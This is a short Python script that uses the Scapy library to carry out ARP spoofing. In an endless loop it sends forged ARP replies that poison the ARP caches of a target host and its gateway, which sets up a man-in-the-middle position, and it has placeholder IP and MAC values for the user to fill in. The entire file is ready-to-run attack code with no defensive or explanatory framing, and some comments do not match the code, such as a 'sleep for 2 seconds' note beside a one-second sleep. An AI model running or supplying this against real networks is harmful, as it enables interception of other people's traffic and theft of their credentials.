from scapy.all import *

# Function to send ARP response packet
def arp_spoof(target_ip, target_mac, spoof_ip):
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, verbose=False)

# Define the target IP and MAC address
target_ip = "10.0.2.3"
target_mac = "52:54:00:12:35:03"  # Replace with the MAC address of the target
gateway_ip = "10.0.2.2"  # Replace with the IP address of the gateway

try:
    while True:
        # Send ARP packets to both the target and the gateway
        arp_spoof(target_ip, target_mac, gateway_ip)
        arp_spoof(gateway_ip, "ff:ff:ff:ff:ff:ff", target_ip)  # Broadcast ARP packets to get the MAC address

        print(f"ARP packets sent to spoof {target_ip} and {gateway_ip}.")
        time.sleep(1)  # Sleep for 2 seconds before sending the next packet

except KeyboardInterrupt:
    print("\nARP spoofing stopped.")
